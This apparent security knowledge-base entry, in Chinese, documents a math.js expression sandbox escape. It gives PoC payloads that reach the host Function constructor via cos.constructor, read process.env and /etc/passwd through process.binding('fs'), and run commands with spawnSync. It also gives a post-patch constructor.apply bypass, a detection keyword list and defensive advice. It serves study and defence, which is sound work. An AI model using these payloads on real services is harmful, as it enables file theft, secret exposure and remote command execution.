---
id: binary-pwn-sandbox-escape-mathjs-cos-constructor-host-function-escape
title: math.js 表达式服务沙箱逃逸：作用域内 JS 函数 cos.constructor("return process")() 取宿主 Function 与 process，无 require 时 process.binding('fs') 读文件、移植 child_process 源码 spawnSync 执行命令；补丁后 cos.constructor.apply(null, "code")() 绕过
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: mathjs-expression-fn-constructor-host-function-escape
tags:
- javascript
- nodejs
- sandbox-escape
- mathjs
- constructor
- function-constructor
- process-binding
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1399
  verified_at: '2026-12-20T01:09:17+08:00'
  notes: 已对照原文核对：calc 探测序列（cos/eval/Function/setTimeout，eval 安全版报错）、cos.constructor("return 1")() 与 Math.floor.constructor、process 与 process.env 回显、require is not defined、Buffer.allocUnsafe+process.binding('fs') 读 /etc/passwd、裁剪 child_process 源码后 spawnSync('/usr/bin/whoami')、2f45600 修复与 3c3517d 的 cos.constructor.apply(null, "code")() 绕过、math.js 自有解析器澄清均一致；process.binding('spawn_sync') 是对 child_process 底层的补充说明；原文未给补丁后绕过验证输出；未复现。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-mathjs-cos-constructor-host-function-escape/
draft: false
kb_aliases:
- math.js 沙箱逃逸
- cos.constructor
- math.js 表达式注入
- math.js 远程代码执行
- constructor.apply(null, code) 绕过
- JS 函数 constructor 取宿主 Function
- math.js process.binding
---

## 一句话结论

math.js 的表达式求值环境不是安全沙箱：虽然 math.js 用自己的解析器（不是 JS eval）、`eval` 被换成安全版且 `Function`/`setTimeout`/`setInterval` 不可见，但表达式作用域里能拿到的普通 JS 函数（如 `cos`）仍是宿主 Realm 的函数对象，`cos.constructor("return 1")()` 即可取到宿主 `Function` 构造器并执行任意 JS；`cos.constructor("return process")()` 拿到宿主 `process`，在 `require` 不可用时用 `process.binding('fs')` 读任意文件，并把 `child_process` 源码裁剪后经表达式运行 `spawnSync` 执行系统命令。维护者修复直接使用 constructor 后，还可用 `cos.constructor.apply(null, "code")()` 绕过。

## 原理

- **math.js 是表达式求值器，不是 JS 沙箱**：math.js 有自己的解析器、数学导向语法与运算符，作用域中的 `sin`、`cos` 等是 JavaScript 函数对象；服务端把不可信表达式交给 math.js（例如在线表达式 API 的 `expr` 参数）时，就是在 Node.js 进程里求值。
- **表层限制**：交互探测可见 `eval` 被安全版取代（`eval("x => x")` 报 `Value expected`、`eval("console.log")` 报 `Undefined symbol console`），`Function`、`setTimeout`、`setInterval` 报 `Undefined symbol Function`；`eval("return 1")` 仍能返回 1，说明被替换的 eval 存在但受限。
- **constructor 链绕过**：函数的 `.constructor` 是宿主 `Function` 构造器，`Math.floor.constructor("return 1")()`、`cos.constructor("return 1")()` 都返回 1——用宿主 Function 在宿主全局作用域编译并执行任意代码。沙箱禁了全局 `Function`/`eval`，却没有封住宿主 JS 函数对象上的 `constructor` 属性（任何函数/方法对象都行，如 `[].filter.constructor`）。
- **取 process、无 require**：`cos.constructor("return process")()` 返回 `[object process]`，`cos.constructor("return process.env")()` 可读出宿主环境变量；而 `cos.constructor("return require")()` 报 `require is not defined`（上下文里没有 require）。
- **无 require 的文件读**：`process.binding('fs')` 暴露 C++ 层 fs 绑定，`Buffer.allocUnsafe(8192)` 作缓冲，`open('/etc/passwd', 0, 0600)` + `read(...)` 即可读任意文件。
- **无 require 的命令执行**：`child_process` 底层走 `process.binding('spawn_sync')`；把 `child_process` 源码删掉未用函数与错误处理、压缩后经表达式运行，再 `return spawnSync('/usr/bin/whoami')`，即可生成任意进程执行 shell 命令。
- **修复与绕过**：维护者先提交修复（2f45600）阻止直接使用构造函数，随后研究者发现（3c3517d）`cos.constructor.apply(null, "code")()` 仍可用，之后一并修复。根因是作用域内 JS 函数对象暴露了 `constructor`，仅移除全局 `Function`/`eval`/`require` 不足以隔离。

## 触发条件

- 服务端把不可信输入交给 math.js（或类似把 JS 函数放进求值作用域的表达式库）求值，且结果或报错可回显；
- 表达式能访问到宿主创建的函数对象（math.js 内置函数必是 JS 函数，`cos` 在作用域内）；
- 求值运行在 Node.js 宿主上下文：`process` 可达，`process.binding` 未被移除；
- 想进一步执行命令时，需能把裁剪后的 `child_process`/spawn_sync 适配代码塞进表达式求值（文章环境为在线表达式 API 后的 Node 进程，实测可读 /etc/passwd 并 spawnSync）。

## 利用步骤

1. 确认可提交 math.js 表达式并回显结果（如在线表达式 API 的 `expr` 参数；`cos` 查询返回 function）。
2. 验证 constructor 链：`cos.constructor("return 1")()` → 1（`Math.floor.constructor("return 1")()` 同理）。
3. 取 process：`cos.constructor("return process")()` → `[object process]`；`cos.constructor("return process.env")()` 查看环境变量。试 `require` 会得到 `require is not defined`。
4. 读文件：`buffer = Buffer.allocUnsafe(8192); process.binding('fs').read(process.binding('fs').open('/etc/passwd', 0, 0600), buffer, 0, 4096); return buffer`，返回 `/etc/passwd` 内容。
5. 命令执行：把 `child_process` 的 JS 源码删减成最小 `spawnSync`（删未用函数和错误处理）经表达式运行，`return spawnSync('/usr/bin/whoami')` 即可拿到 stdout；也可直接用现成的 no-require spawn_sync 适配代码（见 [[binary-pwn-sandbox-escape-nodejs-process-binding-spawn-sync]]）。
6. 若补丁挡住直接 `constructor("...")` 调用，改用 `cos.constructor.apply(null, "code")()` 再执行。

## PoC

```js
// 1) 取宿主 Function 并执行：cos 是 math.js 作用域里的 JS 函数
cos.constructor("return 1")()                  // → 1
Math.floor.constructor("return 1")()           // → 1（等价写法）

// 2) 取 process / 环境变量；require 不可用
cos.constructor("return process")()             // → [object process]
cos.constructor("return process.env")()         // → 宿主 env 对象
cos.constructor("return require")()             // → Error: require is not defined

// 3) 读任意文件：process.binding('fs')，无需 require
buffer = Buffer.allocUnsafe(8192);
process.binding('fs').read(process.binding('fs').open('/etc/passwd', 0, 0600), buffer, 0, 4096);
return buffer                                    // → /etc/passwd 内容

// 4) 执行命令：将 child_process 源码裁剪为最小 spawnSync 并先经表达式运行后
return spawnSync('/usr/bin/whoami')             // → stdout 输出当前用户

// 5) 补丁后的绕过写法（原文记作）
cos.constructor.apply(null, "code")()
```

## 变体与关联

- 补丁后绕过：`cos.constructor.apply(null, "code")()`（原文写法，把代码经 apply 传给 Function 构造器）。
- 其它函数对象来源：`Math.floor.constructor`、`[].filter.constructor`（任意作用域内 JS 函数/方法都带 `constructor`）。
- 同族沙箱逃逸：原生 vm 的 this.constructor.constructor [[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]；safer-eval 的 clearImmediate.constructor [[binary-pwn-sandbox-escape-safer-eval-clearimmediate-constructor-process]]。
- 无 require 的下游能力：process.binding('fs') 文件读写 [[binary-pwn-sandbox-escape-nodejs-process-binding-fs-file-rw]]；process.binding('spawn_sync') 重实现 spawnSync [[binary-pwn-sandbox-escape-nodejs-process-binding-spawn-sync]]。
- 边界：若补丁/配置把函数对象包装成不含宿主 `constructor` 的代理，或把 `process` 移出上下文，则需另找宿主对象入口；Node 官方明确 vm 模块不是安全沙箱，不能把“改用 vm”当成可靠修复。

## 检测与防御

- 检测：表达式输入里出现 `constructor`、`.apply(`、`process`、`binding`、`spawn`、`require`、`Buffer` 等关键词或 `xxx.constructor(` 模式；响应中出现 `/etc/passwd`、env、`require is not defined` 等回显；监控 Node 进程异常 spawn 子进程/异常外连。
- 防御：不要对不可信输入使用 math.js/表达式库求值；必须求值时升级到修复后的版本（2f45600/3c3517d 之后）、把求值作用域限制为白名单且不暴露可被访问 `constructor` 的宿主函数对象（JS 层过滤易被绕过）；真正隔离需放到独立低权限进程/容器并限制文件、网络与子进程能力；不要把 Node 内置 vm 当作安全边界。
